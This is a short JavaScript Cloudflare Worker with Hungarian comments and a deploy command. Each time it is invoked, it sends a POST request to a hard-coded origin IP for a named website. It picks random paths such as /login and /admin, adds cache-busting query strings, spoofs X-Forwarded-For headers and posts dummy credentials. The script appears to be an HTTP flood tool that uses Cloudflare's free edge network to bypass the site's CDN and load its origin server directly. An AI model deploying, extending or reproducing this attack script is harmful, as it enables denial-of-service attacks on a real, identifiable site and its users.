// Cloudflare Workers Free: 100 000 req/nap, edge IP-k, cacheEverything:false
// Deploy: npx wrangler login && npx wrangler deploy
const ORIGIN = "https://78.131.56.109/";
export default {
  async fetch(req) {
    const paths = ["/", "/login", "/register", "/aukciok", "/admin", "/search"];
    const p = paths[Math.floor(Math.random() * paths.length)];
    const r = await fetch(ORIGIN + p + "?r=" + Math.random().toString(36).slice(2), {
      method: "POST",
      headers: {
        Host: "iptaloft.com",
        "Cache-Control": "no-cache",
        "X-Forwarded-For": "10.0.0." + Math.floor(Math.random() * 250 + 2),
        "User-Agent": "Mozilla/5.0",
      },
      body: new URLSearchParams({ email: "a@b.hu", password: "x" }),
      cf: { cacheEverything: false },
    });
    return new Response(`status=${r.status} via CF edge`, { status: 200 });
  },
};
